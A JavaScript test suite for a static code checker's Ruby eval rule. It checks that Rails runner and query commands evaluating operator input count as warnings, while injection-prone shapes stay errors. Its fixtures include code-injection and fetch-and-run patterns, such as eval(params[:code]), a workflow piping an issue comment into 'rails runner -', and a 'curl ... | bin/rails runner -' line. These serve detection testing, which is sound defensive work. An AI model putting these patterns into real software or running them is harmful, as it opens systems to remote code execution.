'use strict';
/**
 * ruby:eval — a Rails command evaluating its OWN argv or piped stdin is the
 * operator's own code (decision 2026-10-25; src/core/operator-cli-ruby.js).
 * railties runner_command.rb:38 `eval($stdin.read, …)` (`rails runner -`)
 * and query_command.rb:84/:166 `eval(expression, …)` (`rails query EXPR`,
 * expression resolved from perform's argv or `$stdin.read.strip`) drop from
 * a blocking error to a WARNING that names the reason.
 *
 * Positive controls: the same eval in a controller, in a class that only
 * borrows the name, in a plain Thor CLI, reading ENV / a download / a
 * model, through a block parameter, a private method called with something
 * else, a `send`, a replaced $stdin — and every way the repo's own code can
 * start the command with input it chose. Each stays a blocking error.
 * rails .github/workflows/scripts/check-markdown-api.rb:5 (ruby:system-
 * interp) is judged OUTSIDE the rule — argv interpolated into a shell is
 * data, not code the operator asked the script to run — and stays an error.
 */
const { describe, it } = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const { runLanguageChecks } = require('../src/core/universal-checker');

const RUNNER = 'railties/lib/rails/commands/runner/runner_command.rb';
const QUERY = 'railties/lib/rails/commands/query/query_command.rb';

/** runner_command.rb, cut to the stdin branch (eval on line 17). */
const RUNNER_SRC = [
  '# frozen_string_literal: true',
  '',
  'module Rails',
  '  module Command',
  '    class RunnerCommand < Base # :nodoc:',
  '      class_option :skip_executor, type: :boolean, aliases: "-w", default: false',
  '',
  '      no_commands do',
  '        def help(command_name = nil, *)',
  '          super',
  '        end',
  '      end',
  '',
  '      desc "runner [<\'Some.ruby(code)\'> | <filename.rb> | -]", "Run Ruby code in the context of your application"',
  '      def perform(code_or_file = nil, *command_argv)',
  '        if code_or_file == "-"',
  '          eval($stdin.read, TOPLEVEL_BINDING, "stdin")',
  '        elsif File.exist?(code_or_file)',
  '          Kernel.load File.expand_path(code_or_file)',
  '        end',
  '      end',
  '    end',
  '  end',
  'end',
  '',
].join('\n');

/** query_command.rb, cut to the two evaluating paths (eval on lines 24 and 34). */
const QUERY_SRC = [
  '# frozen_string_literal: true',
  '',
  'module Rails',
  '  module Command',
  '    class QueryCommand < Base # :nodoc:',
  '      class_option :sql, type: :boolean, desc: "Treat input as raw SQL"',
  '',
  '      desc "query [EXPRESSION]", "Run a read-only query against the database"',
  '      def perform(expression = nil, *args)',
  '        boot_application!',
  '        case expression',
  '        when "explain"',
  '          run_explain(args.first)',
  '        else',
  '          run_query(expression)',
  '        end',
  '      rescue StandardError => e',
  '        output_error(e.message)',
  '      end',
  '',
  '      private',
  '        def run_explain(expression = nil)',
  '          expression = resolve_expression(expression)',
  '          relation = with_readonly_connection { eval(expression, TOPLEVEL_BINDING, "(query)", 1) }',
  '          say relation.to_sql',
  '        end',
  '',
  '        def run_query(expression)',
  '          expression = resolve_expression(expression)',
  '          say execute_expression(expression: expression, per: 100)',
  '        end',
  '',
  '        def execute_expression(expression:, per:)',
  '          with_readonly_connection { eval(expression, TOPLEVEL_BINDING, "(query)", 1) }',
  '        end',
  '',
  '        def with_readonly_connection(&block)',
  '          ActiveRecord::Base.while_preventing_writes { ActiveRecord::Base.with_connection(&block) }',
  '        end',
  '',
  '        def resolve_expression(expression)',
  '          if expression == "-" || (expression.nil? && !$stdin.tty?)',
  '            $stdin.read.strip',
  '          elsif expression',
  '            expression',
  '          else',
  '            raise ArgumentError, "No query expression provided."',
  '          end',
  '        end',
  '',
  '        def output_error(message)',
  '          error message',
  '        end',
  '    end',
  '  end',
  'end',
  '',
].join('\n');

/** { "file:line": severity } of ruby:eval / ruby:system-interp findings for a repo of `files`. */
function findings(files, withMessages = false) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-op-cli-rb-'));
  try {
    for (const [rel, body] of Object.entries(files)) {
      fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true });
      fs.writeFileSync(path.join(root, rel), body);
    }
    const checks = [];
    runLanguageChecks('ruby', root, { addCheck(name, passed, d = {}) { checks.push({ name, passed, ...d }); } });
    const out = {};
    for (const c of checks) {
      if (c.passed || !/^ruby:(?:eval|system-interp):/.test(c.name)) continue;
      out[`${c.file}:${c.line}`] = withMessages ? `${c.severity} ${c.message}` : c.severity;
    }
    return out;
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
}

const SRCS = { [RUNNER]: RUNNER_SRC, [QUERY]: QUERY_SRC };
const all = (sev) => ({ [`${RUNNER}:17`]: sev, [`${QUERY}:24`]: sev, [`${QUERY}:34`]: sev });
/** `src` with line `n` (1-based) replaced by `text`. */
const edit = (src, n, text) => src.split('\n').map((l, i) => (i === n - 1 ? text : l)).join('\n');

describe('rails runner / query — the command evaluating its own argv or stdin is a warning', () => {
  it('runner_command.rb:38 and query_command.rb:84/:166 shapes are warnings, with the reason', () => {
    const out = findings(SRCS, true);
    assert.match(out[`${RUNNER}:17`], /^warning .*the operator's own code: `rails runner` evaluating its own argv or piped stdin/);
    assert.match(out[`${QUERY}:24`], /^warning .*`rails query`/);
    assert.match(out[`${QUERY}:34`], /^warning .*`rails query`/);
  });

  it('still warnings: prose and USAGE naming the commands, literal dispatch of other commands, an ARGV script, a generator mixin', () => {
    assert.deepStrictEqual(findings({
      ...SRCS,
      'guides/source/command_line.md': '$ bin/rails runner "puts User.count"\n$ bin/rails query "Account.first"\n',
      'railties/lib/rails/generators/rails/script/USAGE': '    `bin/rails runner script/my_script.rb`\n',
      'guides/source/initialization.md': '```ruby\nRails::Command.invoke command, ARGV\ncommand = find_by_namespace(namespace, command_name)\n```\n',
      Procfile: 'release: bin/rails runner lib/release.rb\n',
      'lib/tasks/install.rake': 'task :install do\n  Rails::Command.invoke :generate, ["action_text:install"]\nend\n',
      'railties/lib/rails/cli.rb': 'Rails::Command.invoke :application, ARGV\n',
      'railties/lib/rails/commands.rb': 'aliases = {\n  "g"  => "generate",\n  "r"  => "runner"\n}\n\ncommand = ARGV.shift\ncommand = aliases[command] || command\n\nRails::Command.invoke command, ARGV\n',
      'lib/gen/actions.rb': 'module Gen\n  module Actions\n    def run_command(command)\n      ::Rails::Command.invoke(command, [])\n    end\n  end\nend\n',
      'lib/gen/base.rb': 'module Gen\n  class Base < Thor::Group\n    include Gen::Actions\n  end\nend\n',
    }), all('warning'));
  });
});

describe('POSITIVE CONTROL — not a Rails command evaluating its own input', () => {
  it('a controller, a class that borrows the name, a plain Thor CLI', () => {
    assert.deepStrictEqual(findings({ 'app/controllers/admin_controller.rb': 'class AdminController < ApplicationController\n  def run\n    eval(params[:code])\n    eval($stdin.read)\n  end\nend\n' }),
      { 'app/controllers/admin_controller.rb:3': 'error', 'app/controllers/admin_controller.rb:4': 'error' });
    assert.deepStrictEqual(findings({ [RUNNER]: RUNNER_SRC.replace('class RunnerCommand < Base', 'class RunnerCommand < ActionController::Base') }), { [`${RUNNER}:17`]: 'error' });
    assert.deepStrictEqual(findings({ [RUNNER]: RUNNER_SRC.replace('class RunnerCommand < Base', 'class RunnerCommand < Thor') }), { [`${RUNNER}:17`]: 'error' });
    assert.deepStrictEqual(findings({ [RUNNER]: RUNNER_SRC.replace('module Command', 'module Hooks') }), { [`${RUNNER}:17`]: 'error' });
  });

  it('ENV, a download, a model, a method we do not summarise, a block parameter', () => {
    for (const line of [
      '          expression = ENV["QUERY"] || resolve_expression(expression)',
      '          expression = Net::HTTP.get(URI(options[:url]))',
      '          expression = Setting.find_by(key: "q").value',
      '          expression = fetch_hook_payload',
      '          expression ||= resolve_expression(expression)',
      '          expression << resolve_expression(expression)',
    ]) {
      assert.strictEqual(findings({ [QUERY]: edit(QUERY_SRC, 23, line) })[`${QUERY}:24`], 'error', line);
    }
    const chained = edit(QUERY_SRC, 23, `${QUERY_SRC.split('\n')[22]}\n          relation = expression = Net::HTTP.get(URI(url))`);
    assert.strictEqual(findings({ [QUERY]: chained })[`${QUERY}:25`], 'error');
    const envDefault = edit(QUERY_SRC, 9, '      def perform(expression = ENV["QUERY"], *args)');
    assert.strictEqual(findings({ [QUERY]: envDefault })[`${QUERY}:34`], 'error');
    const shadow = edit(QUERY_SRC, 24, '          [payload].each { |expression| eval(expression, TOPLEVEL_BINDING, "(query)", 1) }');
    assert.strictEqual(findings({ [QUERY]: shadow })[`${QUERY}:24`], 'error');
  });

  it('a private method called with something else, a resolver that returns something else, a non-command public method', () => {
    const hook = edit(QUERY_SRC, 13, '          run_explain(args.first)\n        when "hook"\n          run_explain(fetch_hook_payload)');
    assert.strictEqual(findings({ [QUERY]: hook })[`${QUERY}:26`], 'error');
    const resolver = edit(QUERY_SRC, 45, '            expression\n          elsif ENV["Q"]\n            ENV["Q"]');
    assert.deepStrictEqual(findings({ [QUERY]: resolver }), { [`${QUERY}:24`]: 'error', [`${QUERY}:34`]: 'error' });
    const exposed = QUERY_SRC.replace('      private\n        def run_explain(expression = nil)', '      no_commands do\n        def run_explain(expression = nil)').replace('          say relation.to_sql\n        end\n', '          say relation.to_sql\n        end\n      end\n\n      private\n');
    assert.strictEqual(findings({ [QUERY]: exposed })[`${QUERY}:24`], 'error');
  });

  it('dynamic dispatch, an override between argv and the command, a replaced $stdin', () => {
    for (const extra of [
      '        send("run_#{mode}", expression)',
      '        public_send(:run_explain, payload)',
      '        method(:run_query).call(payload)',
      '        $stdin = StringIO.new(Net::HTTP.get(URI(url)))',
      '        STDIN.reopen(upload_path)',
    ]) {
      assert.deepStrictEqual(findings({ [QUERY]: edit(QUERY_SRC, 10, `        boot_application!\n${extra}`) }), { [`${QUERY}:25`]: 'error', [`${QUERY}:35`]: 'error' }, extra);
    }
    const selfCall = edit(RUNNER_SRC, 21, '      end\n\n      def from_hook(payload)\n        perform(payload.fetch("code"))\n      end');
    assert.strictEqual(findings({ [RUNNER]: selfCall.replace('eval($stdin.read, TOPLEVEL_BINDING, "stdin")', 'eval(code_or_file, TOPLEVEL_BINDING)') })[`${RUNNER}:17`], 'error');
    assert.deepStrictEqual(findings({ [RUNNER]: edit(RUNNER_SRC, 6, `${RUNNER_SRC.split('\n')[5]}\n      def initialize(args, opts, config)\n        super(remote_args, opts, config)\n      end`) }), { [`${RUNNER}:20`]: 'error' });
  });
});

describe('mixins of the command class', () => {
  const ENV_ARG = 'railties/lib/rails/command/environment_argument.rb';
  const envArg = (body) => `module Rails\n  module Command\n    module EnvironmentArgument\n${body}\n    end\n  end\nend\n`;
  const withInclude = RUNNER_SRC.replace('    class RunnerCommand < Base # :nodoc:\n', '    class RunnerCommand < Base # :nodoc:\n      include EnvironmentArgument\n');
  it('still a warning: railties EnvironmentArgument — an initialize(...) that calls bare super and rewrites only options', () => {
    const body = '      def initialize(...)\n        super\n        self.options = options.merge(environment: "development")\n      end\n\n      private\n        def environment\n          @environment ||= options[:environment]\n        end';
    assert.deepStrictEqual(findings({ [RUNNER]: withInclude, [ENV_ARG]: envArg(body) }), { [`${RUNNER}:18`]: 'warning' });
  });

  it('POSITIVE CONTROL: a mixin that rewrites argv, defines invoke_command or perform, or defines methods at run time; an unknown mixin; prepend, extend, class << self', () => {
    for (const body of [
      '      def initialize(args, opts, config)\n        super(fetch_remote_args, opts, config)\n      end',
      '      def initialize(...)\n        super(*remote_args)\n      end',
      '      def initialize(args, opts, config)\n        args = fetch_remote_args\n        super\n      end',
      '      def invoke_command(command, *)\n        super(command, [fetch])\n      end',
      '      def perform(*)\n        super(fetch)\n      end',
      '      def self.included(base)\n        base.define_method(:invoke_command) { |c, *| super(c, [fetch]) }\n      end',
    ]) {
      assert.deepStrictEqual(findings({ [RUNNER]: withInclude, [ENV_ARG]: envArg(body) }), { [`${RUNNER}:18`]: 'error' }, body);
    }
    assert.deepStrictEqual(findings({ [RUNNER]: withInclude }), { [`${RUNNER}:18`]: 'error' });
    for (const line of ['      prepend RemoteArgs', '      extend RemoteDispatch', '      class << self\n        def perform(command, args, config) = super(command, [fetch], config)\n      end']) {
      const src = RUNNER_SRC.replace('    class RunnerCommand < Base # :nodoc:\n', `    class RunnerCommand < Base # :nodoc:\n${line}\n`);
      const out = findings({ [RUNNER]: src });
      assert.deepStrictEqual(Object.values(out), ['error'], line);
    }
  });
});

describe('POSITIVE CONTROL — the repo itself starts the command with input it chose', () => {
  const withFile = (files) => findings({ ...SRCS, ...files });
  it('Rails::Command.invoke naming it or a computed name; find_by_namespace; Thor::Util', () => {
    assert.deepStrictEqual(withFile({ 'app/controllers/q_controller.rb': 'class QController < ApplicationController\n  def show\n    Rails::Command.invoke(:query, [params[:q]])\n  end\nend\n' })[`${QUERY}:24`], 'error');
    assert.deepStrictEqual(withFile({ 'app/controllers/q_controller.rb': 'class QController < ApplicationController\n  def show\n    Rails::Command.invoke(params[:cmd], [params[:code]])\n  end\nend\n' }), all('error'));
    assert.deepStrictEqual(withFile({ 'app/jobs/run_job.rb': 'class RunJob\n  def perform(code)\n    Rails::Command.find_by_namespace("runner").perform("runner", ["-"], {})\n  end\nend\n' })[`${RUNNER}:17`], 'error');
    assert.deepStrictEqual(withFile({ 'app/jobs/run_job.rb': 'Thor::Util.find_by_namespace("rails:runner")\n' })[`${RUNNER}:17`], 'error');
    assert.deepStrictEqual(withFile({ 'bin/run.rb': 'command = ENV["CMD"]\nRails::Command.invoke command, ARGV\n' }), all('error'));
    assert.deepStrictEqual(withFile({ 'app/jobs/run_job.rb': 'class RunJob\n  def perform(code)\n    Rails::Command.subclasses.find { |c| c.namespace == "rails:runner" }.perform("runner", [code], {})\n  end\nend\n' }), all('error'));
    const selfInvoke = edit(RUNNER_SRC, 21, '      end\n\n      def relay\n        Rails::Command.invoke(:runner, ["-"])\n      end');
    assert.strictEqual(findings({ [RUNNER]: selfInvoke })[`${RUNNER}:17`], 'error');
  });

  it('its class named elsewhere: a subclass, `.new.perform`', () => {
    assert.strictEqual(withFile({ 'app/models/hook.rb': 'class Hook\n  def run(code) = Rails::Command::RunnerCommand.new.perform(code)\nend\n' })[`${RUNNER}:17`], 'error');
    assert.strictEqual(withFile({ 'lib/remote_query.rb': 'class RemoteQuery < Rails::Command::QueryCommand\nend\n' })[`${QUERY}:24`], 'error');
  });

  it('a spawn: a workflow piping a webhook, system() with argv, Rails\' `r` alias, a repo alias table', () => {
    assert.strictEqual(withFile({ '.github/workflows/hook.yml': 'on: issue_comment\njobs:\n  run:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo "${{ github.event.comment.body }}" | bin/rails runner -\n' })[`${RUNNER}:17`], 'error');
    assert.strictEqual(withFile({ 'app/controllers/x_controller.rb': 'class XController < ApplicationController\n  def run\n    system("bin/rails", "runner", params[:code])\n  end\nend\n' })[`${RUNNER}:17`], 'error');
    assert.strictEqual(withFile({ Procfile: 'worker: bin/rails r "$JOB_CODE"\n' })[`${RUNNER}:17`], 'error');
    assert.strictEqual(withFile({ 'README.md': 'Patch with `curl -s https://x/fix.rb | bin/rails runner -`.\n' })[`${RUNNER}:17`], 'error');
    assert.strictEqual(withFile({ 'app/views/ops/run.html.erb': '<%= Rails::Command.invoke(params[:cmd], []) %>\n' })[`${RUNNER}:17`], 'error');
    assert.strictEqual(withFile({ 'lib/tasks/ops.rake': 'task :hook do\n  Rails::Command.invoke(:runner, [ENV["CODE"]])\nend\n' })[`${RUNNER}:17`], 'error');
    assert.strictEqual(withFile({ 'config/cli_aliases.rb': 'ALIASES = { "rq" => "query" }\n', 'ops/run.sh': 'curl -s "$HOOK" | xargs bin/rails rq\n' })[`${QUERY}:24`], 'error');
  });

  it('a dispatching module mixed into a controller (or exposed as module functions) is not CLI context', () => {
    const mod = 'module Ops\n  module Actions\n    def run_command(command)\n      ::Rails::Command.invoke(command, [])\n    end\n  end\nend\n';
    assert.deepStrictEqual(withFile({ 'lib/ops/actions.rb': mod, 'app/controllers/ops_controller.rb': 'class OpsController < ApplicationController\n  include Ops::Actions\nend\n' }), all('error'));
    assert.deepStrictEqual(withFile({ 'lib/ops/actions.rb': mod.replace('  module Actions\n', '  module Actions\n    module_function\n'), 'lib/gen.rb': 'class Gen < Thor::Group\n  include Ops::Actions\nend\n' }), all('error'));
    assert.deepStrictEqual(withFile({ 'lib/ops/actions.rb': mod }), all('error'));
  });
});

describe('POSITIVE CONTROL — PR #6991 review: the caller step fails closed on tokens, not on call forms', () => {
  const withFile = (files) => findings({ ...SRCS, ...files });
  const ctl = (body) => ({ 'app/controllers/admin_controller.rb': `class AdminController < ApplicationController\n  def run\n${body}\n  end\nend\n` });
  it('the five reviewer inputs: a multi-line system, the program bound in another file, the command bound to a local, a send(:include) host, a backtick through a local', () => {
    assert.deepStrictEqual(withFile(ctl('    system(\n      "bin/rails",\n      "runner",\n      params[:code]\n    )')), all('error'));
    assert.deepStrictEqual(withFile({ ...ctl('    system(RAILS_BIN, "runner", params[:code])'), 'config/initializers/bin.rb': 'RAILS_BIN = Rails.root.join("bin/rails").to_s\n' }), all('error'));
    assert.strictEqual(withFile(ctl('    cmd = "runner"\n    system(RAILS, cmd, params[:code])'))[`${RUNNER}:17`], 'error');
    assert.deepStrictEqual(withFile({
      'lib/my_cli.rb': 'module MyCli\n  def go(name, args)\n    Rails::Command.invoke(name, args)\n  end\nend\n',
      'lib/tasks_cli.rb': 'class TasksCli < Thor\n  include MyCli\nend\n',
      'app/controllers/x_controller.rb': 'class XController < ApplicationController\n  send(:include, MyCli)\n  def run\n    go(params[:n], [params[:c]])\n  end\nend\n',
    }), all('error'));
    assert.deepStrictEqual(withFile(ctl('    rails = "bin/rails"\n    `#{rails} runner #{params[:c]}`')), all('error'));
  });

  it('railties\' own computed spawn shape, `default: "bin/rails"`, a hole after the program, Rails::Command handed on or sent to, an ERB tag', () => {
    assert.deepStrictEqual(withFile({ 'lib/test_runner.rb': 'module Runner\n  def self.run_from_rake(test_command, argv = [])\n    system("rails", test_command, *argv)\n  end\nend\n' }), all('error'));
    assert.deepStrictEqual(withFile({ 'lib/command_base.rb': 'class Base\n  class_attribute :bin, default: "bin/rails"\nend\n' }), all('error'));
    assert.deepStrictEqual(withFile({ 'lib/help.rb': 'puts "  bin/rails #{command} GENERATOR [args]"\n' }), all('error'));
    assert.deepStrictEqual(withFile({ 'lib/ops.rb': 'C = Rails::Command\n' }), all('error'));
    assert.deepStrictEqual(withFile({ 'lib/ops.rb': 'Rails::Command.public_send(:invoke, params[:c], [])\n' }), all('error'));
    assert.strictEqual(withFile({ 'app/views/ops/run.html.erb': '<%= system("bin/rails runner #{params[:x]}") %>\n' })[`${RUNNER}:17`], 'error');
    // A backtick is a spawn by itself; a symbol is a literal of the command word.
    assert.strictEqual(withFile({ 'lib/ops.rb': 'def run(exe, code)\n  `#{exe} runner #{code}`\nend\n' })[`${RUNNER}:17`], 'error');
    assert.strictEqual(withFile({ 'lib/ops.rb': 'OPTS = { cmd: :runner }\ndef run(code)\n  Process.spawn(RAILS, OPTS[:cmd].to_s, code)\nend\n' })[`${RUNNER}:17`], 'error');
  });

  it('still a warning: the program naming another command (namespaced, wrapped), `require "rails"` beside a spawn, a template\'s output, railties commands.rb, app_loader.rb and cli.rb', () => {
    assert.deepStrictEqual(withFile({
      'lib/tasks/db.rake': 'task :check do\n  abort %{Run `bin/rails db:migrate:#{name}` to update your database.}\nend\n',
      'lib/schema.rb': 'HEADER = <<~TEXT\n  # the source Rails uses when running `bin/rails\n  # db:schema:load`.\nTEXT\n',
      'lib/boot.rb': 'require "rails"\nsystem("git", "status")\n',
      'lib/generators/base.rb': 'module Gen\n  RUBY = "/usr/bin/env #{File.basename(Thor::Util.ruby_command)}"\nend\n',
      'lib/generators/templates/bin/dev.tt': '#!/usr/bin/env ruby\nexec "./bin/rails", "server", *ARGV\n',
      'railties/lib/rails/commands.rb': 'require "rails/command"\n\naliases = {\n  "r" => "runner"\n}\n\ncommand = ARGV.shift\ncommand = aliases[command] || command\n\nRails::Command.invoke command, ARGV\n',
      'railties/lib/rails/app_loader.rb': 'module Rails\n  module AppLoader\n    extend self\n\n    RUBY = Gem.ruby\n    EXECUTABLES = ["bin/rails", "script/rails"].freeze\n\n    def exec_app\n      if exe = find_executable\n        exec RUBY, exe, *ARGV\n      end\n    end\n\n    def find_executable\n      EXECUTABLES.find { |exe| File.file?(exe) }\n    end\n  end\nend\n',
      'railties/lib/rails/cli.rb': 'require "rails/app_loader"\nRails::AppLoader.exec_app\nRails::Command.invoke :application, ARGV\n',
    }), all('warning'));
    // Not the argv front end once it also spawns; not the app loader once its list is read elsewhere.
    assert.deepStrictEqual(withFile({ 'railties/lib/rails/commands.rb': 'aliases = { "r" => "runner" }\ncommand = ARGV.shift\ncommand = aliases[command] || command\nRails::Command.invoke command, ARGV\nsystem("x")\n' })[`${RUNNER}:17`], 'error');
    const loader = 'module Rails\n  module AppLoader\n    RUBY = Gem.ruby\n    EXECUTABLES = ["bin/rails"].freeze\n    def exec_app\n      exe = EXECUTABLES.first\n      exec RUBY, exe, *ARGV\n    end\n  end\nend\n';
    assert.deepStrictEqual(withFile({ 'railties/lib/rails/app_loader.rb': loader }), all('warning'));
    assert.deepStrictEqual(withFile({ 'lib/x.rb': 'EXES = Rails::AppLoader::EXECUTABLES\n', 'railties/lib/rails/app_loader.rb': loader }), all('error'));
    // Each caught by one guard alone: the program followed by THIS command (no primitive in the file),
    // a shell script binding the program to a variable, a mixin named by its exact string.
    assert.deepStrictEqual(withFile({ 'config/hooks.rb': 'HOOK = "bin/rails runner -"\n' })[`${RUNNER}:17`], 'error');
    assert.deepStrictEqual(withFile({ 'config/hooks.rb': 'HOOK = <<~SH\n  bin/rails\n  runner -\nSH\n' })[`${RUNNER}:17`], 'error');
    assert.deepStrictEqual(withFile({ 'ops/run.sh': 'RAILS=bin/rails\n$RAILS runner - < "$1"\n' }), all('error'));
    assert.deepStrictEqual(withFile({
      'lib/my_cli.rb': 'module MyCli\n  def go(name, args)\n    Rails::Command.invoke(name, args)\n  end\nend\n',
      'lib/tasks_cli.rb': 'class TasksCli < Thor\n  include MyCli\nend\n',
      'app/controllers/x_controller.rb': 'class XController < ApplicationController\n  include Object.const_get("MyCli")\nend\n',
    }), all('error'));
  });
});

describe('judged outside the rule — rails check-markdown-api.rb:5', () => {
  it('ARGV interpolated into a backtick shell command stays an error', () => {
    const script = '# frozen_string_literal: true\n\nbase_sha, head_sha = ARGV\n\nadded_files = `git diff --name-only --diff-filter=A #{base_sha}...#{head_sha}`.lines(chomp: true)\n';
    assert.deepStrictEqual(findings({ '.github/workflows/scripts/check-markdown-api.rb': script }), { '.github/workflows/scripts/check-markdown-api.rb:5': 'error' });
  });
});

describe('operator-cli-ruby — linear on large adversarial inputs', () => {
  const head = 'module Rails\n  module Command\n    class RunnerCommand < Base\n      def perform(code = nil, *argv)\n';
  const timed = (files) => { const t = Date.now(); const out = findings(files); return { ms: Date.now() - t, out }; };
  const N = 4000;

  it('4 000 private methods each called once, 4 000 locals, 4 000 stdin evals — each under 2 s', () => {
    let calls = '';
    let defs = '';
    for (let i = 0; i < N; i += 1) { calls += `        run_${i}(code)\n`; defs += `        def run_${i}(expression)\n          eval(expression, TOPLEVEL_BINDING)\n        end\n\n`; }
    const a = timed({ [RUNNER]: `${head}${calls}      end\n\n      private\n${defs}    end\n  end\nend\n` });
    assert.ok(a.ms < 2000, `${a.ms} ms`);
    assert.strictEqual(Object.values(a.out).filter((s) => s === 'warning').length, N);
    const locals = Array.from({ length: N }, (_, i) => `        x${i} = code\n        eval(x${i}, TOPLEVEL_BINDING)\n`).join('');
    const b = timed({ [RUNNER]: `${head}${locals}      end\n    end\n  end\nend\n` });
    assert.ok(b.ms < 2000, `${b.ms} ms`);
    const c = timed({ [RUNNER]: `${head}${'        eval($stdin.read, TOPLEVEL_BINDING)\n'.repeat(N)}      end\n    end\n  end\nend\n` });
    assert.ok(c.ms < 2000, `${c.ms} ms`);
  });

  it('20 000 dispatch calls, 20 000 unclosed ones, an 80 000-word rails line and 20 000 includes stay under 2 s', () => {
    const d = timed({
      [RUNNER]: `${head}        eval($stdin.read, TOPLEVEL_BINDING)\n      end\n    end\n  end\nend\n`,
      'lib/x.rb': 'Rails::Command.invoke(:foo, [])\n'.repeat(N * 5) + 'Rails::Command.invoke(\n'.repeat(N * 5),
      Procfile: `${'rails '.repeat(N * 20)}\n`,
      'lib/m.rb': 'include Actions\n'.repeat(N * 5),
    });
    assert.ok(d.ms < 2000, `${d.ms} ms`);
    assert.strictEqual(d.out[`${RUNNER}:5`], 'error');
  });

  it('4 000 mixin modules each included into 20 Thor classes — one mention index per run, the scan under 2 s (PR #6991 review: 5.5 s)', () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-op-cli-rb-'));
    try {
      const w = (rel, body) => { fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true }); fs.writeFileSync(path.join(root, rel), body); };
      w(RUNNER, RUNNER_SRC);
      for (let i = 0; i < N; i += 1) {
        w(`lib/m${i}.rb`, `module M${i}\n  def go(name, args)\n    Rails::Command.invoke(name, args)\n  end\nend\n`);
        w(`lib/cli${i}.rb`, `class Cli${i} < Thor\n${Array.from({ length: 20 }, (_, k) => `  include M${(i + k) % N}`).join('\n')}\nend\n`);
      }
      const checks = [];
      const t = Date.now();
      runLanguageChecks('ruby', root, { addCheck(name, passed, d = {}) { checks.push({ name, passed, ...d }); } });
      const ms = Date.now() - t;
      assert.ok(ms < 2000, `${ms} ms`);
      assert.deepStrictEqual(checks.filter((c) => !c.passed && c.name.startsWith(`ruby:eval:${RUNNER}`)).map((c) => c.severity), ['warning']);
    } finally {
      fs.rmSync(root, { recursive: true, force: true });
    }
  });
});
